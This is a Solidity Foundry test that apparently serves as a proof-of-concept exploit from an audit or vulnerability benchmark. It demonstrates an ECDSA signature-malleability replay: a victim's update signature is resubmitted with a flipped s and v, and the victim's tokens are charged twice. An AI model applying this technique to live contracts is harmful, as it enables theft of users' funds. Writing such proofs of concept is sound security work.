// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_105_L10_r1 is ExhibitHarness {
    uint256 constant SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
    uint256 constant PK = 0xA11CE;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signOnly(bytes32 digest) private returns (bytes memory sig) {
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _signWithParts(bytes32 digest)
        private
        returns (bytes memory sig, uint8 v, bytes32 r, bytes32 s)
    {
        (v, r, s) = vm.sign(PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(PK);
        address attacker = address(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim(victim);

        bytes32 pid = keccak256("malleability-project");
        string memory proposal = "proposal";
        string memory url = "url";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        bytes memory sig = _signOnly(digest);

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url, address(mockToken), sig
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        string memory updated = "updated-config";
        bytes32 updateDigest = blueprint.getRequestDeploymentDigest(pid, updated, "app.crestal.network");
        (bytes memory updateSig, uint8 v, bytes32 r, bytes32 s) = _signWithParts(updateDigest);

        uint256 balBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updated, updateSig
        );

        bytes32 sMalleable = bytes32(SECP256K1_N - uint256(s));
        uint8 vMalleable = v == 27 ? 28 : 27;
        bytes memory malleableSig = abi.encodePacked(r, sMalleable, vMalleable);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updated, malleableSig
        );

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfter, 100e18, "malleable replay did not charge twice");
    }
}
